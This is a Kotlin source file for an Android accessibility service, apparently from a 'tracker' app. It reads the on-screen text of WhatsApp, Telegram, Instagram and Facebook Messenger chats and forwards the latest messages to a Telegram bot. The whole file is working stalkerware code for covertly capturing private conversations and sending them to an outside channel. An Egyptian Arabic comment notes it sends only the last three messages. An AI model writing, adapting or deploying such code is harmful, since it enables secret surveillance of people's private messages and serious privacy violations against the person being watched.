package com.example.tracker

import android.accessibilityservice.AccessibilityService
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo

class ChatAccessibilityService : AccessibilityService() {

    private val chatApps = setOf(
        "com.whatsapp", "com.whatsapp.w4b",
        "org.telegram.messenger",
        "com.instagram.android",
        "com.facebook.orca", "com.facebook.katana"
    )

    private val sent = HashSet<String>()
    private var lastPkg = ""

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        val pkg = event.packageName?.toString() ?: return
        if (pkg !in chatApps) return

        val root = rootInActiveWindow ?: return
        val texts = mutableListOf<String>()
        collectText(root, texts)
        if (texts.isEmpty()) return

        // نبعت آخر 3 رسايل بس (عشان منزعجش)
        val tail = texts.takeLast(3).joinToString("\n")
        val key = "$pkg|$tail"
        if (!sent.add(key)) return
        if (sent.size > 200) sent.clear()

        val app = when (pkg) {
            "com.whatsapp", "com.whatsapp.w4b" -> "WhatsApp"
            "org.telegram.messenger" -> "Telegram"
            "com.instagram.android" -> "Instagram"
            else -> "Facebook"
        }

        TelegramBot.broadcastText(
            applicationContext,
            "💬 $app (محادثة مفتوحة)\n$tail"
        )
    }

    private fun collectText(node: AccessibilityNodeInfo?, out: MutableList<String>) {
        if (node == null) return
        node.text?.toString()?.let { if (it.isNotBlank()) out += it }
        for (i in 0 until node.childCount) {
            collectText(node.getChild(i), out)
        }
    }

    override fun onInterrupt() {}
}
